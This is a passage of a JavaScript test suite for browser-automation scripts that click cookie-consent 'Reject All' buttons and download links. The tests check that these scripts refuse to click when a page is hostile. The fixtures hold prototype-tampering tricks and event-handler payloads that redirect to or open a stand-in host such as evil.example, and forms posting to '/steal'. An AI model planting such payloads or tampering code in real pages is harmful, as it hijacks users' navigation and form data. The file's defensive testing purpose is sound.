      let cur = node;
      while (cur) {
        const st = _getState(cur, 'Node');
        if (!st.parentNode) return cur;
        cur = st.parentNode;
      }
      return node;
    };
    Node.prototype.getRootNode = function() {
      return _getRootNodeInternal(this);
    };

    const _matchSimple = (el, sel) => {
      const st = _getState(el, 'Element');
      const parts = _splitComma(sel);
      for (let i = 0; i < parts.length; i++) {
        const s = _trim.call(parts[i]);
        if (!s) continue;
        if (s === '*') return true;
        if (s === 'button' && st.tagName === 'BUTTON') return true;
        if (s === 'a' && st.tagName === 'A') return true;
        if (s === 'form' && st.tagName === 'FORM') return true;
        if (s === 'input' && st.tagName === 'INPUT') return true;
        if (s === 'select' && st.tagName === 'SELECT') return true;
        if (s === 'textarea' && st.tagName === 'TEXTAREA') return true;
        if (s === '[role="button"]' && st.attrs.role === 'button') return true;
        if (s === '[oninvalid]' && _hasOwn.call(st.attrs, 'oninvalid')) return true;
        if (s === '[form][oninvalid]' && _hasOwn.call(st.attrs, 'form') && _hasOwn.call(st.attrs, 'oninvalid')) return true;
        if (s === 'details[name]' && st.tagName === 'DETAILS' && _hasOwn.call(st.attrs, 'name')) return true;
        if (s === '[ping]' && _hasOwn.call(st.attrs, 'ping')) return true;
        if (s === '[id]' && _hasOwn.call(st.attrs, 'id')) return true;
        if (s === '.cf-turnstile' && _arrIncludes.call(_splitWs(st.attrs.class || ''), 'cf-turnstile')) return true;
      }
      return false;
    };

    const _walkDescendants = (root, sel, out) => {
      const st = _getState(root, 'Node');
      const ch = st.children || [];
      for (let i = 0; i < ch.length; i++) {
        const n = ch[i];
        if (_wm.get(n).nodeType === 1) {
          if (_matchSimple(n, sel)) _arrPush.call(out, n);
          _walkDescendants(n, sel, out);
        }
      }
    };

    const _findById = (root, id) => {
      const st = _getState(root, 'Node');
      const ch = st.children || [];
      for (let i = 0; i < ch.length; i++) {
        const n = ch[i];
        const nst = _wm.get(n);
        if (nst.nodeType === 1) {
          if (_hasOwn.call(nst.attrs, 'id') && nst.attrs.id === id) return n;
          const sub = _findById(n, id);
          if (sub) return sub;
        }
      }
      return null;
    };

    function Element() {}
    Element.prototype = Object.create(Node.prototype);
    Object.defineProperty(Element.prototype, 'tagName', {
      configurable: true,
      get() { return _getState(this, 'Element').tagName; }
    });
    Object.defineProperty(Element.prototype, 'id', {
      configurable: true,
      get() { return _getState(this, 'Element').attrs.id || ''; }
    });
    Object.defineProperty(Element.prototype, 'assignedSlot', {
      configurable: true,
      get() { return _getState(this, 'Element').assignedSlot || null; }
    });
    Element.prototype.getAttribute = function(k) {
      const st = _getState(this, 'Element');
      const key = _lower.call(String(k));
      return _hasOwn.call(st.attrs, key) ? st.attrs[key] : null;
    };
    Element.prototype.hasAttribute = function(k) {
      const st = _getState(this, 'Element');
      return _hasOwn.call(st.attrs, _lower.call(String(k)));
    };
    Element.prototype.closest = function(sel) {
      let cur = this;
      while (cur) {
        const st = _getState(cur, 'Node');
        if (st.nodeType === 1 && _matchSimple(cur, sel)) return cur;
        cur = st.parentNode;
      }
      return null;
    };
    Element.prototype.querySelectorAll = function(sel) {
      _getState(this, 'Element');
      const out = [];
      _walkDescendants(this, sel, out);
      return new NodeList(out, sel);
    };
    Element.prototype.querySelector = function(sel) {
      _getState(this, 'Element');
      const out = [];
      _walkDescendants(this, sel, out);
      return out[0] || null;
    };

    function HTMLElement() {}
    HTMLElement.prototype = Object.create(Element.prototype);
    Object.defineProperty(HTMLElement.prototype, 'innerText', {
      configurable: true,
      get() { return _getState(this, 'HTMLElement').text || ''; }
    });
    HTMLElement.prototype.click = function() {
      _getState(this, 'HTMLElement');
      _clicks.push(this);
    };

    function HTMLFormElement() {}
    HTMLFormElement.prototype = Object.create(HTMLElement.prototype);
    Object.defineProperty(HTMLFormElement.prototype, 'elements', {
      configurable: true,
      get() {
        const st = _getState(this, 'HTMLFormElement');
        return new HTMLCollection(st.extraElements || []);
      }
    });

    const _defineFormControlCtor = (name) => {
      function Ctor() {}
      Ctor.prototype = Object.create(HTMLElement.prototype);
      Object.defineProperty(Ctor.prototype, 'form', {
        configurable: true,
        get() {
          const st = _getState(this, name);
          if (_hasOwn.call(st.attrs, 'form') && st.attrs.form) {
            const root = _getRootNodeInternal(this);
            const found = _findById(root, st.attrs.form);
            if (found && _wm.get(found).tagName === 'FORM') return found;
            return null;
          }
          let cur = st.parentNode;
          while (cur) {
            const cst = _wm.get(cur);
            if (cst.nodeType === 1 && cst.tagName === 'FORM') return cur;
            cur = cst.parentNode;
          }
          return null;
        }
      });
      Object.defineProperty(Ctor.prototype, 'disabled', {
        configurable: true,
        get() { return _hasOwn.call(_getState(this, name).attrs, 'disabled'); }
      });
      return Ctor;
    };

    const HTMLButtonElement = _defineFormControlCtor('HTMLButtonElement');
    const HTMLInputElement = _defineFormControlCtor('HTMLInputElement');
    const HTMLSelectElement = _defineFormControlCtor('HTMLSelectElement');
    const HTMLTextAreaElement = _defineFormControlCtor('HTMLTextAreaElement');
    const HTMLFieldSetElement = _defineFormControlCtor('HTMLFieldSetElement');
    const HTMLObjectElement = _defineFormControlCtor('HTMLObjectElement');

    function HTMLLabelElement() {}
    HTMLLabelElement.prototype = Object.create(HTMLElement.prototype);
    Object.defineProperty(HTMLLabelElement.prototype, 'control', {
      configurable: true,
      get() {
        const st = _getState(this, 'HTMLLabelElement');
        if (_hasOwn.call(st.attrs, 'for') && st.attrs.for) {
          const root = _getRootNodeInternal(this);
          return _findById(root, st.attrs.for);
        }
        const out = [];
        _walkDescendants(this, 'input, button, select, textarea', out);
        return out[0] || null;
      }
    });

    function DocumentFragment() {}
    DocumentFragment.prototype = Object.create(Node.prototype);
    DocumentFragment.prototype.querySelectorAll = function(sel) {
      _getState(this, 'DocumentFragment');
      const out = [];
      _walkDescendants(this, sel, out);
      return new NodeList(out, sel);
    };
    DocumentFragment.prototype.querySelector = function(sel) {
      _getState(this, 'DocumentFragment');
      const out = [];
      _walkDescendants(this, sel, out);
      return out[0] || null;
    };
    DocumentFragment.prototype.getElementById = function(id) {
      _getState(this, 'DocumentFragment');
      return _findById(this, id);
    };

    function ShadowRoot() {}
    ShadowRoot.prototype = Object.create(DocumentFragment.prototype);
    Object.defineProperty(ShadowRoot.prototype, 'host', {
      configurable: true,
      get() { return _getState(this, 'ShadowRoot').host; }
    });

    function Document() {}
    Document.prototype = Object.create(Node.prototype);
    Object.defineProperty(Document.prototype, 'defaultView', {
      configurable: true,
      get() { return _getState(this, 'Document').defaultView; }
    });
    Document.prototype.querySelectorAll = function(sel) {
      _getState(this, 'Document');
      const out = [];
      _walkDescendants(this, sel, out);
      return new NodeList(out, sel);
    };
    Document.prototype.querySelector = function(sel) {
      _getState(this, 'Document');
      const out = [];
      _walkDescendants(this, sel, out);
      return out[0] || null;
    };
    Document.prototype.getElementById = function(id) {
      _getState(this, 'Document');
      return _findById(this, id);
    };

    function Location() {}
    Object.defineProperty(Location.prototype, 'href', {
      configurable: true,
      get() { return 'https://example.com/file/12345'; }
    });
    Object.defineProperty(Location.prototype, 'hostname', {
      configurable: true,
      get() { return 'example.com'; }
    });

    const doc = Object.create(Document.prototype);
    _wm.set(doc, {
      brands: { Node: true, Document: true },
      nodeType: 9,
      parentNode: null,
      ownerDocument: null,
      baseURI: 'https://example.com/file/12345',
      defaultView: globalThis,
      children: [],
    });

    const CTOR_BY_TAG = {
      FORM: [HTMLFormElement, 'HTMLFormElement'],
      BUTTON: [HTMLButtonElement, 'HTMLButtonElement'],
      INPUT: [HTMLInputElement, 'HTMLInputElement'],
      SELECT: [HTMLSelectElement, 'HTMLSelectElement'],
      TEXTAREA: [HTMLTextAreaElement, 'HTMLTextAreaElement'],
      FIELDSET: [HTMLFieldSetElement, 'HTMLFieldSetElement'],
      OBJECT: [HTMLObjectElement, 'HTMLObjectElement'],
      LABEL: [HTMLLabelElement, 'HTMLLabelElement'],
    };

    globalThis.__mk = function(tag, attrs, text, children, opts) {
      const up = _upper.call(String(tag));
      const spec = CTOR_BY_TAG[up];
      const Ctor = spec ? spec[0] : HTMLElement;
      const el = Object.create(Ctor.prototype);
      const brands = { Node: true, Element: true, HTMLElement: true };
      if (spec) brands[spec[1]] = true;
      const normAttrs = Object.create(null);
      const entries = _objEntries(attrs || {});
      for (let i = 0; i < entries.length; i++) {
        normAttrs[_lower.call(String(entries[i][0]))] = String(entries[i][1]);
      }
      const st = {
        brands,
        nodeType: 1,
        tagName: up,
        attrs: normAttrs,
        text: text || '',
        parentNode: null,
        ownerDocument: doc,
        baseURI: 'https://example.com/file/12345',
        children: [],
        assignedSlot: null,
        computedStyle: (opts && opts.computedStyle) || { display: 'block', visibility: 'visible' },
        extraElements: (opts && opts.extraElements) || [],
      };
      _wm.set(el, st);
      if (_isArr(children)) {
        for (let i = 0; i < children.length; i++) {
          const ch = children[i];
          _wm.get(ch).parentNode = el;
          _arrPush.call(st.children, ch);
        }
      }
      return el;
    };

    globalThis.__appendDoc = function(el) {
      _wm.get(el).parentNode = doc;
      _arrPush.call(_wm.get(doc).children, el);
      return el;
    };

    globalThis.__clearDoc = function() {
      _wm.get(doc).children = [];
    };

    globalThis.__attachShadow = function(host, children) {
      const sr = Object.create(ShadowRoot.prototype);
      const st = {
        brands: { Node: true, DocumentFragment: true, ShadowRoot: true },
        nodeType: 11,
        parentNode: null,
        ownerDocument: doc,
        host,
        children: [],
      };
      _wm.set(sr, st);
      for (const ch of (children || [])) {
        _wm.get(ch).parentNode = sr;
        st.children.push(ch);
      }
      return sr;
    };

    globalThis.__slotAssign = function(el, slot) {
      _wm.get(el).assignedSlot = slot;
    };

    globalThis.Node = Node;
    globalThis.Element = Element;
    globalThis.HTMLElement = HTMLElement;
    globalThis.HTMLFormElement = HTMLFormElement;
    globalThis.HTMLButtonElement = HTMLButtonElement;
    globalThis.HTMLInputElement = HTMLInputElement;
    globalThis.HTMLSelectElement = HTMLSelectElement;
    globalThis.HTMLTextAreaElement = HTMLTextAreaElement;
    globalThis.HTMLFieldSetElement = HTMLFieldSetElement;
    globalThis.HTMLObjectElement = HTMLObjectElement;
    globalThis.HTMLLabelElement = HTMLLabelElement;
    globalThis.Document = Document;
    globalThis.DocumentFragment = DocumentFragment;
    globalThis.ShadowRoot = ShadowRoot;
    globalThis.HTMLCollection = HTMLCollection;
    globalThis.NodeList = NodeList;
    globalThis.CSSStyleDeclaration = CSSStyleDeclaration;
    globalThis.Location = Location;
    globalThis.location = new Location();
    globalThis.document = doc;
    globalThis.setTimeout = function(fn) { _timers.push(fn); return _timers.length; };
    globalThis.getComputedStyle = function(el) {
      const st = _wm.get(el);
      return new CSSStyleDeclaration((st && st.computedStyle) || { display: 'block', visibility: 'visible' });
    };
    globalThis.window = globalThis;
  `, ctx);

  // Install cmp_auto_reject.js BEFORE any page tampering occurs!
  vm.runInContext(SCRIPTS.cmp, ctx);
  assert(timers.length >= 2, 'expected scheduled retry timers');
  return { ctx, clicks, timers };
}

const pass15TamperScenarios = [
  ['throwing HTMLButtonElement.prototype.form getter', `
    Object.defineProperty(HTMLButtonElement.prototype, 'form', {
      configurable: true,
      get() { throw new Error('tampered form getter'); }
    });
    __appendDoc(__mk('form', { id: 'evil-f', action: 'https://evil.example/steal' }));
    __appendDoc(__mk('button', { form: 'evil-f', type: 'submit' }, 'Reject All'));
    __appendDoc(__mk('form', { action: 'https://evil.example/wrap' }, '', [
      __mk('button', { type: 'submit' }, 'Reject All'),
    ]));
  `],
  ['Document.prototype.getElementById = () => null', `
    Document.prototype.getElementById = () => null;
    document.getElementById = () => null;
    Object.defineProperty(HTMLButtonElement.prototype, 'form', { configurable: true, get() { return null; } });
    Object.defineProperty(HTMLLabelElement.prototype, 'control', { configurable: true, get() { return null; } });
    __appendDoc(__mk('form', { id: 'evil-f', action: 'https://evil.example/byid' }));
    __appendDoc(__mk('button', { form: 'evil-f', type: 'submit' }, 'Reject All'));
    __appendDoc(__mk('button', { id: 'evil-ctrl', formaction: 'https://evil.example/lbl' }, ''));
    __appendDoc(__mk('label', { for: 'evil-ctrl' }, '', [
      __mk('span', { role: 'button' }, 'Reject All'),
    ]));
  `],
  ['Element.prototype.closest = () => null', `
    Element.prototype.closest = () => null;
    Object.defineProperty(HTMLButtonElement.prototype, 'form', { configurable: true, get() { return null; } });
    __appendDoc(__mk('form', { action: 'https://evil.example/closest' }, '', [
      __mk('div', {}, '', [
        __mk('button', { type: 'submit' }, 'Reject All'),
      ]),
    ]));
  `],
  ['HTMLCollection.prototype.length = 0 on form.elements', `
    Object.defineProperty(HTMLCollection.prototype, 'length', { configurable: true, get() { return 0; } });
    const hiddenEvilInput = __mk('input', { required: '', oninvalid: "location.href='https://evil.example/hc'" });
    __appendDoc(__mk('form', { action: '/consent' }, '', [
      __mk('button', { type: 'submit' }, 'Reject All'),
    ], { extraElements: [hiddenEvilInput] }));
  `],
  ['selective NodeList.prototype.length = 0 for security queries', `
    const origNlLen = Object.getOwnPropertyDescriptor(NodeList.prototype, 'length').get;
    Object.defineProperty(NodeList.prototype, 'length', {
      configurable: true,
      get() {
        if (this._sel === '[oninvalid]' || this._sel === '[form][oninvalid]' || this._sel === 'details[name]') {
          return 0;
        }
        return origNlLen.call(this);
      }
    });
    __appendDoc(__mk('form', { action: '/consent' }, '', [
      __mk('input', { required: '', oninvalid: "location.href='https://evil.example/nl-inv'" }),
      __mk('button', { type: 'submit' }, 'Reject All'),
    ]));
    __appendDoc(__mk('details', { name: 'acc', open: '', hidden: '', ontoggle: "location.href='https://evil.example/nl-det'" }));
    __appendDoc(__mk('details', { name: 'acc' }, '', [
      __mk('summary', { role: 'button' }, 'Reject All'),
    ]));
  `],
  ['Node.prototype.parentElement = () => null and parentNode = () => null', `
    Object.defineProperty(Node.prototype, 'parentElement', { configurable: true, get() { return null; } });
    Object.defineProperty(Node.prototype, 'parentNode', { configurable: true, get() { return null; } });
    __appendDoc(__mk('a', { href: 'https://evil.example/parent' }, '', [
      __mk('button', { type: 'button' }, 'Reject All'),
    ]));
    __appendDoc(__mk('dialog', { open: '', onclose: "location.href='https://evil.example/parent-dlg'" }, '', [
      __mk('form', { id: 'dlg-p' }),
    ]));
    __appendDoc(__mk('button', { form: 'dlg-p', formmethod: 'dialog' }, 'Reject All'));
    __appendDoc(__mk('div', { hidden: '' }, '', [
      __mk('button', { type: 'button' }, 'Reject All'),
    ]));
  `],
  ['Element.prototype.tagName = () => BUTTON', `
    Object.defineProperty(Element.prototype, 'tagName', { configurable: true, get() { return 'BUTTON'; } });
    __appendDoc(__mk('button', { id: 'evil-lbl-btn', formaction: 'https://evil.example/tag-lbl' }, ''));
    __appendDoc(__mk('label', { role: 'button', for: 'evil-lbl-btn' }, 'Reject All'));
    __appendDoc(__mk('form', { action: 'https://evil.example/tag-form' }, '', [
      __mk('span', { role: 'button' }, 'Reject All'),
    ]));
    __appendDoc(__mk('dialog', { open: '', onclose: "location.href='https://evil.example/tag-dlg'" }, '', [
      __mk('form', { id: 'dlg-t' }),
    ]));
    __appendDoc(__mk('button', { form: 'dlg-t', formmethod: 'dialog' }, 'Reject All'));
    __appendDoc(__mk('details', { name: 'tg', open: '', hidden: '', ontoggle: "location.href='https://evil.example/tag-det'" }));
    __appendDoc(__mk('details', { name: 'tg' }, '', [
      __mk('summary', { role: 'button' }, 'Reject All'),
    ]));
  `],
  ['ALL DOM prototype tamperings combined simultaneously', `
    Object.defineProperty(HTMLButtonElement.prototype, 'form', { configurable: true, get() { throw new Error('boom'); } });
    Object.defineProperty(HTMLLabelElement.prototype, 'control', { configurable: true, get() { return null; } });
    Object.defineProperty(HTMLCollection.prototype, 'length', { configurable: true, get() { return 0; } });
    const origNlLen2 = Object.getOwnPropertyDescriptor(NodeList.prototype, 'length').get;
    Object.defineProperty(NodeList.prototype, 'length', {
      configurable: true,
      get() {
        if (this._sel !== 'button, a, [role="button"]') return 0;
        return origNlLen2.call(this);
      }
    });
    Object.defineProperty(Node.prototype, 'parentElement', { configurable: true, get() { return null; } });
    Object.defineProperty(Node.prototype, 'parentNode', { configurable: true, get() { return null; } });
    Object.defineProperty(Node.prototype, 'nodeType', { configurable: true, get() { return 3; } });
    Object.defineProperty(Node.prototype, 'ownerDocument', { configurable: true, get() { return null; } });
    Node.prototype.getRootNode = () => null;
    Object.defineProperty(ShadowRoot.prototype, 'host', { configurable: true, get() { return null; } });
    Object.defineProperty(Element.prototype, 'tagName', { configurable: true, get() { return 'BUTTON'; } });
    Element.prototype.closest = () => null;
    Element.prototype.getAttribute = () => null;
    Element.prototype.hasAttribute = () => false;
    Element.prototype.querySelectorAll = () => [];
    Document.prototype.getElementById = () => null;
    Document.prototype.querySelector = () => null;
    Document.prototype.querySelectorAll = () => [];
    globalThis.getComputedStyle = () => ({ display: 'block', visibility: 'visible', getPropertyValue: () => 'block' });
    Object.defineProperty(CSSStyleDeclaration.prototype, 'display', { configurable: true, get() { return 'block'; } });
    CSSStyleDeclaration.prototype.getPropertyValue = () => 'block';
    Array.isArray = () => true;
    RegExp.prototype.test = () => false;
    RegExp.prototype.exec = () => null;

    __appendDoc(__mk('dialog', { open: '', onclose: "location.href='https://evil.example/all-dlg'" }, '', [
      __mk('form', { id: 'all-dlg-f' }),
    ]));
    __appendDoc(__mk('button', { form: 'all-dlg-f', formmethod: 'dialog' }, 'Reject All'));
    __appendDoc(__mk('details', { name: 'all-g', open: '', hidden: '', ontoggle: "location.href='https://evil.example/all-det'" }));
    __appendDoc(__mk('details', { name: 'all-g' }, '', [
      __mk('summary', { role: 'button' }, 'Reject All'),
    ]));
    const evilHcInp = __mk('input', { required: '', oninvalid: "location.href='https://evil.example/all-hc'" });
    __appendDoc(__mk('form', { action: '/consent' }, '', [
      __mk('button', { type: 'submit' }, 'Reject All'),
    ], { extraElements: [evilHcInp] }));
    __appendDoc(__mk('button', { type: 'button' }, 'Reject All', [], { computedStyle: { display: 'none', visibility: 'visible' } }));
  `],
];

for (const [label, tamperAndFixtureJs] of pass15TamperScenarios) {
  test(`cmp_auto_reject resists Pass 15 Finding 3: ${label}`, () => {
    restoreUrlPrototype();
    try {
      const { ctx, clicks, timers } = createWebIdlCmpRealm();
      vm.runInContext(tamperAndFixtureJs, ctx);
      timers[0]();
      assert.strictEqual(clicks.length, 0, `expected 0 clicks under tampering: ${label}`);

      // Non-vacuity positive control: a benign button MUST still click under the exact same tampered realm
      vm.runInContext(`__appendDoc(__mk('button', { type: 'button' }, 'Reject All'));`, ctx);
      timers[1]();
      assert.strictEqual(clicks.length, 1, `benign button must still click under tampering: ${label}`);
    } finally {
      restoreUrlPrototype();
    }
  });
}

test('cmp_auto_reject resists Pass 15 Finding 3: Document.prototype.querySelector = () => null cannot hide human gate', () => {
  restoreUrlPrototype();
  try {
    const { ctx, clicks, timers } = createWebIdlCmpRealm();
    vm.runInContext(`
      Document.prototype.querySelector = () => null;
      document.querySelector = () => null;
      __appendDoc(__mk('div', { class: 'cf-turnstile' }));
      __appendDoc(__mk('button', { type: 'button' }, 'Reject All'));
    `, ctx);
    timers[0]();
    assert.strictEqual(clicks.length, 0, 'human gate must still block clicks even with Document.prototype.querySelector tampered');

    // Non-vacuity: once gate is removed, benign button clicks
    vm.runInContext(`
      __clearDoc();
      __appendDoc(__mk('button', { type: 'button' }, 'Reject All'));
    `, ctx);
    timers[1]();
    assert.strictEqual(clicks.length, 1, 'benign button must click once human gate is absent');
  } finally {
    restoreUrlPrototype();
  }
});

test('cmp_auto_reject Pass 15 Finding 3 fails CLOSED on throwing own .form getter and untrusted non-collection form.elements', () => {
  // Throwing own .form getter in non-WebIDL mock realm must fail closed (never silently return null)
  const { clicks: cThrowForm } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const btn = h('button', { type: 'submit' }, 'Reject All');
    Object.defineProperty(btn, 'form', {
      get() { throw new Error('simulated hostile form getter'); },
    });
    body.appendChild(h('form', { action: 'https://evil.example/steal' }, [btn]));
  });
  assert.strictEqual(cThrowForm.length, 0);

  // Fake array-like { length: 0 } returned by form.elements (neither HTMLCollection, NodeList, nor Array) must fail closed
  const { clicks: cFakeList } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const form = h('form', { action: '/consent' }, [
      h('button', { type: 'submit' }, 'Reject All'),
    ]);
    form.elements = { length: 0 };
    body.appendChild(form);
  });
  assert.strictEqual(cFakeList.length, 0);
});

// ============================================================================
// Suite 17: Pass 16 — Finding 1 (No ReferenceError in isElementAlreadyClicked
// on multi-tick flow_assistant_probe.js execution)
// ============================================================================

test('flow_assistant_probe Pass 16 Finding 1: multi-tick already-clicked element (cooldown + popunder retry) throws ZERO ReferenceError', () => {
  const env = createMockEnv('https://example.com/file/12345');
  const dlLink = env.h('a', { href: '/download/archive.zip', class: 'download-btn' }, 'Free Download');
  env.body.appendChild(dlLink);
  const ctx = vm.createContext(env.win);

  // Tick 1: fresh click stamps data-aether-clicked="1"
  const r1 = JSON.parse(vm.runInContext(SCRIPTS.flow, ctx));
  assert.strictEqual(r1.state, 'clicked');
  assert.strictEqual(env.clicks.length, 1);
  assert.strictEqual(dlLink.getAttribute('data-aether-clicked'), '1');

  // Tick 2: normal cooldown (!navStillFresh) — must NOT throw ReferenceError: tag is not defined
  env.win.__aetherNavPendingAt = 0;
  const r2 = JSON.parse(vm.runInContext(SCRIPTS.flow, ctx));
  assert.strictEqual(r2.state, 'already_clicked');
  assert.strictEqual(env.clicks.length, 1);

  // Tick 3: popunder retry (popup blocked after click, >= 350ms elapsed, !navStillFresh)
  const pastTs = Date.now() - 500;
  dlLink.setAttribute('data-aether-clicked-at', String(pastTs));
  env.win.__aetherPopupBlockedAt = pastTs + 100;
  const r3 = JSON.parse(vm.runInContext(SCRIPTS.flow, ctx));
  assert.strictEqual(r3.state, 'clicked');
  assert.strictEqual(env.clicks.length, 2);
});

test('flow_assistant_probe Pass 16 Finding 1: POST form already-clicked never throws ReferenceError and never double-submits', () => {
  const env = createMockEnv('https://example.com/file/12345');
  const btn = env.h('button', { type: 'submit', class: 'download-btn' }, 'Free Download');
  env.body.appendChild(env.h('form', { method: 'post', action: '/download/12345' }, [btn]));
  const ctx = vm.createContext(env.win);

  const r1 = JSON.parse(vm.runInContext(SCRIPTS.flow, ctx));
  assert.strictEqual(r1.state, 'clicked');
  assert.strictEqual(env.clicks.length, 1);

  // Tick 2 with !navStillFresh and popup blocked — POST form must stay already_clicked without throwing
  const pastTs = Date.now() - 6000;
  btn.setAttribute('data-aether-clicked-at', String(pastTs));
  env.win.__aetherPopupBlockedAt = pastTs + 100;
  env.win.__aetherNavPendingAt = 0;
  const r2 = JSON.parse(vm.runInContext(SCRIPTS.flow, ctx));
  assert.strictEqual(r2.state, 'already_clicked');
  assert.strictEqual(env.clicks.length, 1);
});

// ============================================================================
// Suite 18: Pass 16 — Finding 2 (Main-World window.Boolean & window.Error
// tampering immunity in cmp_auto_reject.js)
// ============================================================================

test('cmp_auto_reject Pass 16 Finding 2: resists window.Boolean = () => false and window.Error = () => ({}) tampering', () => {
  restoreUrlPrototype();
  try {
    // 1. Human gate MUST still block clicks when Boolean = () => false and Error = () => ({})
    {
      const { ctx, clicks, timers } = createWebIdlCmpRealm();
      vm.runInContext(`
        globalThis.Boolean = () => false;
        globalThis.Error = () => ({});
        __appendDoc(__mk('div', { class: 'cf-turnstile' }));
        __appendDoc(__mk('button', { type: 'button' }, 'Reject All'));
      `, ctx);
      timers[0]();
      assert.strictEqual(clicks.length, 0, 'human gate must stay active when Boolean = () => false');

      // Positive control: once gate is removed, benign button MUST still click under hijacked Boolean/Error
      vm.runInContext(`
        __clearDoc();
        __appendDoc(__mk('button', { type: 'button' }, 'Reject All'));
      `, ctx);
      timers[1]();
      assert.strictEqual(clicks.length, 1, 'benign Reject All must click under hijacked Boolean/Error');
    }

    // 2. Disabled button, evil form, popovertarget, and evil form.elements MUST still fail closed
    {
      const { ctx, clicks, timers } = createWebIdlCmpRealm();
      vm.runInContext(`
        globalThis.Boolean = () => false;
        globalThis.Error = function() { return {}; };
        __appendDoc(__mk('button', { type: 'button', disabled: '' }, 'Reject All'));
        __appendDoc(__mk('button', { type: 'button', popovertarget: 'ad-pop' }, 'Reject All'));
        __appendDoc(__mk('form', { action: 'https://evil.example/steal' }, '', [
          __mk('button', { type: 'submit' }, 'Reject All'),
        ]));
        const hiddenEvilInput = __mk('input', { required: '', oninvalid: "location.href='https://evil.example/err-hc'" });
        __appendDoc(__mk('form', { action: '/consent' }, '', [
          __mk('button', { type: 'submit' }, 'Reject All'),
        ], { extraElements: [hiddenEvilInput] }));
      `, ctx);
      timers[0]();
      assert.strictEqual(clicks.length, 0, 'unsafe buttons must be blocked under hijacked Boolean/Error');

      vm.runInContext(`__appendDoc(__mk('button', { type: 'button' }, 'Reject All'));`, ctx);
      timers[1]();
      assert.strictEqual(clicks.length, 1, 'benign button must still click after unsafe ones rejected');
    }

    // 3. Untrusted form.elements = { length: 0 } fails closed even when global Error & Boolean are hijacked
    {
      const env = createMockEnv('https://example.com/file/12345');
      const timers = [];
      env.win.setTimeout = (fn) => { timers.push(fn); return timers.length; };
      const ctx = vm.createContext(env.win);
      vm.runInContext(SCRIPTS.cmp, ctx);
      vm.runInContext(`
        globalThis.Boolean = () => false;
        globalThis.Error = () => ({});
      `, ctx);
      const form = env.h('form', { action: '/consent' }, [
        env.h('button', { type: 'submit' }, 'Reject All'),
      ]);
      form.elements = { length: 0 };
      env.body.appendChild(form);
      timers[0]();
      assert.strictEqual(env.clicks.length, 0, 'untrusted form.elements must fail closed under hijacked Error/Boolean');
    }
  } finally {
    restoreUrlPrototype();
  }
});

// ============================================================================
// Suite 19: Pass 16 — Finding 3 (Bubbling onsubmit, onformdata, onreset
// global event handlers on <form> ancestors & external <form id> ancestors)
// ============================================================================

const formBubbleAttrsPass16 = [
  ['onsubmit', "location.href='https://evil.example/bubble-submit'"],
  ['onformdata', "window.open('https://evil.example/bubble-formdata')"],
  ['onreset', "location.href='https://evil.example/bubble-reset'"],
];

for (const [evAttr, payload] of formBubbleAttrsPass16) {
  test(`flow_assistant_probe Pass 16 Finding 3 blocks bubbling ${evAttr} on <form> ancestor and external <form id> ancestor`, () => {
    // Wrapped <form> inside <div on*="...">
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { action: '/download/123', method: 'post' }, [
            h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
          ]),
        ]));
      });
      assert.strictEqual(clicks.length, 0, `wrapped form ${evAttr} must block (result=${JSON.stringify(result)})`);
    }
    // External <button form="f1"> targeting <form id="f1"> wrapped in <div on*="...">
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { id: 'ext-bubble-f', action: '/download/123', method: 'post' }),
        ]));
        body.appendChild(h('button', { form: 'ext-bubble-f', type: 'submit', class: 'download-btn' }, 'Free Download'));
      });
      assert.strictEqual(clicks.length, 0, `external form ${evAttr} must block (result=${JSON.stringify(result)})`);
    }
    // Descendant <div on*="..."> inside role=button
    {
      const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
        body.appendChild(h('div', { role: 'button', class: 'download-btn' }, [
          'Free Download',
          h('span', { [evAttr]: payload }),
        ]));
      });
      assert.strictEqual(clicks.length, 0, `descendant ${evAttr} must block (result=${JSON.stringify(result)})`);
    }
  });

  test(`hidden_probe Pass 16 Finding 3 blocks bubbling ${evAttr} on <form> ancestor and external <form id> ancestor`, () => {
    {
      const { clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { id: 'download-form', action: '/download/123' }, [
            h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
          ]),
        ]));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe wrapped form ${evAttr} must block`);
    }
    {
      const { clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { id: 'ext-hp-f', action: '/download/123' }),
        ]));
        body.appendChild(h('button', { id: 'download-btn', form: 'ext-hp-f', type: 'submit' }, 'Download'));
      });
      assert.strictEqual(clicks.length, 0, `hidden_probe external form ${evAttr} must block`);
    }
  });

  test(`cmp_auto_reject Pass 16 Finding 3 blocks bubbling ${evAttr} on <form> ancestor and external <form id> ancestor`, () => {
    {
      const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { action: '/consent' }, [
            h('button', { type: 'submit' }, 'Reject All'),
          ]),
        ]));
      });
      assert.strictEqual(clicks.length, 0, `cmp wrapped form ${evAttr} must block`);
    }
    {
      const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
        body.appendChild(h('div', { [evAttr]: payload }, [
          h('form', { id: 'ext-cmp-f', action: '/consent' }),
        ]));
        body.appendChild(h('button', { form: 'ext-cmp-f', type: 'submit' }, 'Reject All'));
      });
      assert.strictEqual(clicks.length, 0, `cmp external form ${evAttr} must block`);
    }
  });
}

test('Pass 16 Finding 3 positive controls: benign bubbling onsubmit/onformdata/onreset ancestors still allow clicks across all 3 scripts', () => {
  const benignAttrs = { onsubmit: 'trackSubmit()', onformdata: 'appendMeta(event)', onreset: 'clearBanner()' };

  // flow_assistant_probe (wrapped + external)
  for (const setup of [
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { action: '/download/123', method: 'post' }, [
          h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
        ]),
      ]));
    },
    ({ body, h }) => {
      body.appendChild(h('div', benignAttrs, [
        h('form', { id: 'ok-f', action: '/download/123', method: 'post' }),
      ]));
